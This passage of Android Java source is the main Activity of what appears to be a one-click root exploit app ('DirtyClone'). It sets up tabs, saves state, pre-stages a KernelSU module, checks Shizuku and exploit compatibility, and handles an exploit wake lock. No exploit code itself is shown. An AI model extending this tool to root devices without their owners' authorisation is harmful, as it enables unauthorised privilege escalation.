        tabBar.setBackground(new ColorDrawable(0xFFFFFFFF));
        tabBar.setElevation(dp(6));
        tabBar.setPadding(0, dp(4), 0, dp(4));

        tabHome = makeTab("Home", v -> selectTab(1));
        tabLogs = makeTab("Logs", v -> selectTab(2));
        tabHistory = makeTab("History", v -> selectTab(3));
        tabAbout = makeTab("About", v -> selectTab(4));
        tabBar.addView(tabHome);
        tabBar.addView(tabLogs);
        tabBar.addView(tabHistory);
        tabBar.addView(tabAbout);

        int tabBarId = View.generateViewId();
        tabBar.setId(tabBarId);

        RelativeLayout.LayoutParams topLp = new RelativeLayout.LayoutParams(
                RelativeLayout.LayoutParams.MATCH_PARENT, RelativeLayout.LayoutParams.MATCH_PARENT);
        topLp.addRule(RelativeLayout.ABOVE, tabBarId);
        root.addView(topAndContent, topLp);

        RelativeLayout.LayoutParams tabLp = new RelativeLayout.LayoutParams(
                RelativeLayout.LayoutParams.MATCH_PARENT, RelativeLayout.LayoutParams.WRAP_CONTENT);
        tabLp.addRule(RelativeLayout.ALIGN_PARENT_BOTTOM);
        root.addView(tabBar, tabLp);

        setContentView(root);

        selectTab(1);

        runConsumed = attemptAlreadyRecordedForThisBoot();

        if (state != null && state.containsKey(STATE_OUTPUT)) {
            output.setText(state.getString(STATE_OUTPUT, ""));
            runConsumed |= state.getBoolean(STATE_RUN_CONSUMED, false);
            startButton.setEnabled(!runConsumed && state.getBoolean(STATE_START_ENABLED, true));
        } else {
            report("Ready.\n");
        }

        preStageKsuModule();
        updateShizukuStatus();
        updateCompatStatusUI();

        if (getIntent() != null && getIntent().getBooleanExtra("restore", false)) {
            getIntent().removeExtra("restore");
            root.post(this::restore);
        }

        if (RootConfig.compatStatus == 2) {
            startButton.setEnabled(false);
            report("Compatibility: patched — One-click root disabled\n");
        }
    }

    @Override protected void onResume() {
        super.onResume();
        updateShizukuStatus();
    }

    @Override protected void onSaveInstanceState(Bundle outState) {
        outState.putString(STATE_OUTPUT, output == null ? "" : output.getText().toString());
        outState.putBoolean(STATE_START_ENABLED, startButton == null || startButton.isEnabled());
        outState.putBoolean(STATE_RUN_CONSUMED, runConsumed);
        super.onSaveInstanceState(outState);
    }

    @Override protected void onNewIntent(Intent intent) {
        super.onNewIntent(intent);
        setIntent(intent);
        if (intent.getBooleanExtra("restore", false)) {
            restore();
        }
    }

    @Override protected void onDestroy() {
        releaseExploitWakeLock();
        Sa previous = heldSa;
        heldSa = null;
        if (previous != null) previous.close();
        super.onDestroy();
    }

    void report(String message) {
        Log.i("DirtyClone", message == null ? "" : message);
        runOnUiThread(() -> output.append(message == null ? "" : message));
    }
}
